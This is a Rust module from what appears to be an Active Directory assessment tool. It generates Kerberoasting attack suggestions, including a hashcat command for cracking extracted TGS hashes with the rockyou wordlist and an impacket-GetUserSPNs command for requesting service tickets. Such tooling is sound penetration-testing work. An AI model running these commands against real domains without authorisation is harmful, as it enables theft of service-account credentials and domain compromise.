use super::*;

pub(super) fn append(
    result: &ScanResult,
    dc: &str,
    domain: &str,
    suggestions: &mut Vec<AttackSuggestion>,
) {
    // Kerberoastable accounts - native extraction already done, just suggest cracking
    if !result.tgs_hashes.is_empty() {
        let enabled_admin: Vec<_> = result
            .kerberoastable_users
            .iter()
            .filter(|u| u.enabled && u.admin_count)
            .collect();
        suggestions.push(AttackSuggestion {
            id:       "kerberoast-crack",
            title:    "Crack Kerberoast TGS hashes",
            severity: if !enabled_admin.is_empty() { "CRITICAL" } else { "HIGH" },
            tool:     "hashcat",
            command:  "hashcat -m 13100 tgs_hashes.txt /usr/share/wordlists/rockyou.txt --rules-file /usr/share/hashcat/rules/best64.rule".into(),
            why:      format!("{} TGS hash(es) extracted natively{}",
                result.tgs_hashes.len(),
                if !enabled_admin.is_empty() {
                    format!(", {} service account(s) have adminCount=1", enabled_admin.len())
                } else { String::new() }
            ),
        });
    } else if !result.kerberoastable_users.is_empty() {
        // TGS extraction failed (e.g. wrong port/connectivity) - suggest impacket fallback
        let count = result.kerberoastable_users.len();
        suggestions.push(AttackSuggestion {
            id:       "kerberoast-fallback",
            title:    "Kerberoast - native extraction failed, use impacket",
            severity: "HIGH",
            tool:     "impacket",
            command:  format!(
                "impacket-GetUserSPNs -request -dc-ip {dc} {domain}/user:password -outputfile tgs_hashes.txt",
                dc = dc, domain = domain
            ),
            why:      format!("{} kerberoastable account(s) found but TGS extraction failed", count),
        });
    }
}
